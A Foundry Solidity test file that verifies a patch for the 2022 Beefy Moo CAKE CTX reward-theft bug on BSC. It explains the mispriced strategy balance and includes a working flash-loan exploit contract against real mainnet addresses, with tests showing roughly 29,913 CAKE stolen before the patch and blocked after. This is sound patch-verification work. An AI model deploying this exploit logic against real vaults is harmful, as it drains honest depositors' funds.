// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Beefy "Moo CAKE CTX" reward theft (BSC, Nov 2022).
//
// StrategySyrup.balanceOf() counted only the CAKE held and staked, not the CAKE already
// accrued in PancakeSwap's MasterChef. Any enterStaking()/leaveStaking() pays that pending
// CAKE out to the strategy, so the vault's share price jumps the moment the strategy touches
// MasterChef - including inside the attacker's own deposit (vault.deposit prices the shares
// first, then earn() -> strategy.deposit() -> enterStaking() realizes the rewards).
//
// The patch (patch/src/StrategySyrup.sol) adds `pendingCake(0, strategy)` to balanceOf(), so a
// deposit is priced against the rewards it is about to realize, and caps the SmartChef
// withdrawal in withdraw() at the SYRUP actually staked (the pending CAKE counted in
// balanceOf() is paid out by leaveStaking(), not withdrawn from the SmartChef).
//
// The source on BscScan reproduces the on-chain runtime (solc 0.6.6, optimizer off); the
// patched copy is compiled with the same settings into patch/runtime/<strategy>.hex and
// etched over the strategy here. StrategySyrup has no immutables and the patch adds no state.
//
// Run: _shared/run_poc.sh 2022-11-MooCAKECTX_exp -vv

interface IVBUSDPatch {
    function mint(uint256 mintAmount) external;
    function redeemUnderlying(uint256 redeemAmount) external;
}

interface IVCAKEPatch {
    function borrow(uint256 borrowAmount) external;
    function repayBorrow(uint256 repayAmount) external;
}

interface IBeefyVaultPatch {
    function deposit(uint256 amount) external;
    function depositAll() external;
    function withdrawAll() external;
    function balance() external view returns (uint256);
    function getPricePerFullShare() external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function balanceOf(address) external view returns (uint256);
}

interface IStrategySyrupPatch {
    function harvest() external;
    function withdraw(uint256 amount) external;
    function balanceOf() external view returns (uint256);
    function balanceOfPool() external view returns (uint256);
    function balanceOfCake() external view returns (uint256);
}

interface IUnitrollerPatch {
    function enterMarkets(address[] calldata vTokens) external;
}

address constant STRATEGY = 0xC2562DD7E4CAeE53DF0f9cD7d4dDDAa53bcD3D9b;
address constant VAULT = 0x489afbAED0Ea796712c9A6d366C16CA3876D8184;
address constant CAKE_ADDR = 0x0E09FaBB73Bd3Ade0a17ECC321fD13a19e81cE82;
address constant SYRUP_BAR = 0x009cF7bC57584b7998236eff51b98A168DceA9B0; // holds CAKE, used to fund honest users

/// One-shot harvester, as in test/MooCAKECTX_exp.sol: calls harvest() from its constructor
/// (extcodesize == 0), which passes the strategy's `!isContract` check.
contract PatchHarvest {
    constructor() {
        IStrategySyrupPatch(STRATEGY).harvest();
    }
}

/// The attack from test/MooCAKECTX_exp.sol (ContractTest.testExploit + DPPFlashLoanCall),
/// moved into its own contract so it runs against both versions. `withHarvest = false`
/// drops the `new Harvest()` step (the PoC's comment notes the profit is higher without it).
contract MooAttacker {
    IERC20 WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
    IERC20 CTK = IERC20(0xA8c2B8eec3d368C0253ad3dae65a5F2BBB89c929);
    IERC20 BUSD = IERC20(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
    IERC20 CAKE = IERC20(CAKE_ADDR);
    IVBUSDPatch vBUSD = IVBUSDPatch(0x95c78222B3D6e262426483D42CfA53685A67Ab9D);
    IVCAKEPatch vCAKE = IVCAKEPatch(0x86aC3974e2BD0d60825230fa6F355fF11409df5c);
    Uni_Router_V2 Router = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    IUnitrollerPatch unitroller = IUnitrollerPatch(0xfD36E2c2a6789Db23113685031d7F16329158384);
    IBeefyVaultPatch beefyVault = IBeefyVaultPatch(VAULT);
    address constant dodo = 0x0fe261aeE0d1C4DFdDee4102E82Dd425999065F4;
    address constant SmartChef = 0xF35d63Df93f32e025bce4A1B98dcEC1fe07AD892;

    bool withHarvest;

    function run(bool _withHarvest) external payable {
        withHarvest = _withHarvest;
        address(WBNB).call{value: 3 ether}("");
        WBNBToCTK();
        CTK.transfer(address(SmartChef), CTK.balanceOf(address(this)));
        DVM(dodo).flashLoan(0, 400_000 * 1e18, address(this), new bytes(1));
    }

    function DPPFlashLoanCall(address, uint256, uint256, bytes calldata) external {
        address[] memory cTokens = new address[](2);
        cTokens[0] = address(vBUSD);
        cTokens[1] = address(vCAKE);
        unitroller.enterMarkets(cTokens);
        BUSD.approve(address(vBUSD), type(uint256).max);
        vBUSD.mint(BUSD.balanceOf(address(this)));
        vCAKE.borrow(50_000 * 1e18);
        CAKE.approve(address(beefyVault), type(uint256).max);
        beefyVault.depositAll();
        if (withHarvest) new PatchHarvest();
        beefyVault.withdrawAll();
        CAKE.approve(address(vCAKE), type(uint256).max);
        vCAKE.repayBorrow(50_000 * 1e18);
        vBUSD.redeemUnderlying(400_000 * 1e18);
        BUSD.transfer(dodo, 400_000 * 1e18);
    }

    function WBNBToCTK() internal {
        WBNB.approve(address(Router), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(CTK);
        Router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            WBNB.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
    }
}

contract MooCAKECTXPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc2562dd7e4caee53df0f9cd7d4dddaa53bcd3d9b.hex";
    IERC20 constant CAKE = IERC20(CAKE_ADDR);
    IBeefyVaultPatch constant vault = IBeefyVaultPatch(VAULT);
    IStrategySyrupPatch constant strategy = IStrategySyrupPatch(STRATEGY);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 22_832_427);
        vm.deal(address(this), 10 ether);
        vm.label(STRATEGY, "StrategySyrup");
        vm.label(VAULT, "BeefyVault mooCakeCTX");
    }

    function _applyPatch() internal {
        vm.etch(STRATEGY, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// CREATE2 with a fixed salt: the fork state already has code at the plain CREATE addresses.
    function _newAttacker() internal returns (MooAttacker) {
        return new MooAttacker{salt: bytes32(uint256(0x4d4f4f))}();
    }

    /// At the fork block the SmartChef holds less CTK than the strategy's pending CTK reward, so
    /// every SmartChef deposit/withdraw by the strategy reverts ("BEP20: transfer amount exceeds
    /// balance") until someone tops it up - the attacker's CTK donation did exactly that. Honest-flow
    /// tests make the same 3 BNB -> CTK donation first so they exercise the patched code, not this.
    function _topUpSmartChefCTK() internal {
        IERC20 WBNB = IERC20(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
        IERC20 CTK = IERC20(0xA8c2B8eec3d368C0253ad3dae65a5F2BBB89c929);
        Uni_Router_V2 router = Uni_Router_V2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
        address(WBNB).call{value: 3 ether}("");
        WBNB.approve(address(router), type(uint256).max);
        address[] memory path = new address[](2);
        path[0] = address(WBNB);
        path[1] = address(CTK);
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            WBNB.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );
        CTK.transfer(0xF35d63Df93f32e025bce4A1B98dcEC1fe07AD892, CTK.balanceOf(address(this)));
    }

    function _fund(address who, uint256 amount) internal {
        vm.prank(SYRUP_BAR);
        CAKE.transfer(who, amount);
    }

    /// Control: on the original strategy the deposit -> harvest -> withdraw sandwich nets ~29,913 CAKE.
    function test_vulnerable_harvestSandwichStealsRewards() public {
        MooAttacker attacker = _newAttacker();
        attacker.run{value: 3 ether}(true);
        uint256 profit = CAKE.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker CAKE profit", profit, 18);
        assertEq(profit, 29_913_717_660_761_050_982_637, "PoC profit reproduced");
    }

    /// Control: the harvest step is not even needed - the deposit itself realizes the pending CAKE.
    function test_vulnerable_depositAloneRealizesRewards() public {
        MooAttacker attacker = _newAttacker();
        attacker.run{value: 3 ether}(false);
        uint256 profit = CAKE.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable (no harvest step): attacker CAKE profit", profit, 18);
        assertGt(profit, 29_913 ether, "more than with the harvest step");
    }

    /// Patched: the same attack is priced against the pending rewards, the round trip returns
    /// less than the 50,000 CAKE borrowed, so the Venus repayment fails and the whole tx reverts.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 supplyBefore = vault.totalSupply();
        uint256 poolBefore = vault.balance();
        uint256 priceBefore = vault.getPricePerFullShare();
        emit log_named_decimal_uint("patched: vault balance() incl. pending CAKE", poolBefore, 18);
        emit log_named_decimal_uint("patched: price per share", priceBefore, 18);

        MooAttacker attacker = _newAttacker();
        // the vault returns < 50,000 CAKE, so the Venus repayBorrow(50,000 CAKE) cannot be paid
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run{value: 3 ether}(true);

        assertEq(CAKE.balanceOf(address(attacker)), 0, "attacker keeps no CAKE");
        assertEq(vault.totalSupply(), supplyBefore, "no shares minted or burned");
        assertEq(vault.balance(), poolBefore, "honest depositors' pool untouched");
        assertEq(vault.getPricePerFullShare(), priceBefore, "share price untouched");
    }

    /// Patched: the deposit/withdraw-only variant (no harvest) is blocked for the same reason.
    function test_patched_depositOnlyVariantBlocked() public {
        _applyPatch();
        uint256 poolBefore = vault.balance();
        MooAttacker attacker = _newAttacker();
        // the vault returns < 50,000 CAKE, so the Venus repayBorrow(50,000 CAKE) cannot be paid
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run{value: 3 ether}(false);
        assertEq(CAKE.balanceOf(address(attacker)), 0, "attacker keeps no CAKE");
        assertEq(vault.balance(), poolBefore, "honest depositors' pool untouched");
    }

    /// Patched: what the attacker's round trip now returns, measured directly (no Venus/DODO):
    /// 50,000 CAKE in, deposit -> harvest -> withdraw out is less than 50,000.
    function test_patched_sandwichRoundTripLosesMoney() public {
        _applyPatch();
        _topUpSmartChefCTK();
        address mallory = makeAddr("mallory");
        _fund(mallory, 50_000 ether);
        vm.startPrank(mallory, mallory);
        CAKE.approve(VAULT, type(uint256).max);
        vault.deposit(50_000 ether);
        strategy.harvest(); // EOA caller, the !isContract check passes
        vault.withdrawAll();
        vm.stopPrank();
        uint256 back = CAKE.balanceOf(mallory);
        emit log_named_decimal_uint("patched: CAKE back from 50,000 CAKE sandwich", back, 18);
        assertLt(back, 50_000 ether, "the sandwich no longer profits");
    }

    /// Patched: an honest deposit is priced fairly and withdraws its principal minus the 0.1% fee,
    /// without diluting existing holders.
    function test_patched_honestDepositWithdrawRoundTrip() public {
        _applyPatch();
        _topUpSmartChefCTK();
        address alice = makeAddr("alice");
        _fund(alice, 1_000 ether);
        uint256 priceBefore = vault.getPricePerFullShare();

        vm.startPrank(alice, alice);
        CAKE.approve(VAULT, type(uint256).max);
        vault.deposit(1_000 ether);
        uint256 priceAfterDeposit = vault.getPricePerFullShare();
        vault.withdrawAll();
        vm.stopPrank();

        uint256 back = CAKE.balanceOf(alice);
        emit log_named_decimal_uint("patched: price before deposit", priceBefore, 18);
        emit log_named_decimal_uint("patched: price after deposit", priceAfterDeposit, 18);
        emit log_named_decimal_uint("patched: alice CAKE back from 1,000", back, 18);
        assertGe(priceAfterDeposit + 1, priceBefore, "existing holders not diluted");
        assertApproxEqRel(back, 999 ether, 1e14, "principal minus the 0.1% withdrawal fee");
    }

    /// Patched: harvest() still compounds; the price only moves by the 5% harvest fee on the rewards.
    function test_patched_harvestStillCompounds() public {
        _applyPatch();
        _topUpSmartChefCTK();
        uint256 pending = strategy.balanceOf() - strategy.balanceOfPool() - strategy.balanceOfCake();
        uint256 poolBefore = strategy.balanceOfPool();
        address keeper = makeAddr("keeper");
        vm.prank(keeper, keeper);
        strategy.harvest();
        emit log_named_decimal_uint("patched: pending CAKE counted before harvest", pending, 18);
        emit log_named_decimal_uint("patched: staked CAKE after harvest", strategy.balanceOfPool(), 18);
        assertGt(strategy.balanceOfPool(), poolBefore + (pending * 90) / 100, "rewards re-staked");
        assertEq(strategy.balanceOf() - strategy.balanceOfPool() - strategy.balanceOfCake(), 0, "nothing left pending");
    }

    /// Patched: the vault can pull the whole strategy balance (staked + pending) - withdraw() caps the
    /// SmartChef withdrawal at the staked SYRUP and leaveStaking() pays the pending CAKE.
    function test_patched_vaultCanWithdrawWholeStrategyBalance() public {
        _applyPatch();
        _topUpSmartChefCTK();
        uint256 all = strategy.balanceOf();
        assertGt(all, strategy.balanceOfPool() + strategy.balanceOfCake(), "pending CAKE is counted");
        uint256 vaultBefore = CAKE.balanceOf(VAULT);
        vm.prank(VAULT);
        strategy.withdraw(all);
        uint256 got = CAKE.balanceOf(VAULT) - vaultBefore;
        emit log_named_decimal_uint("patched: vault received", got, 18);
        assertEq(got, all - (all * 10) / 10_000, "everything minus the 0.1% fee");
    }
}
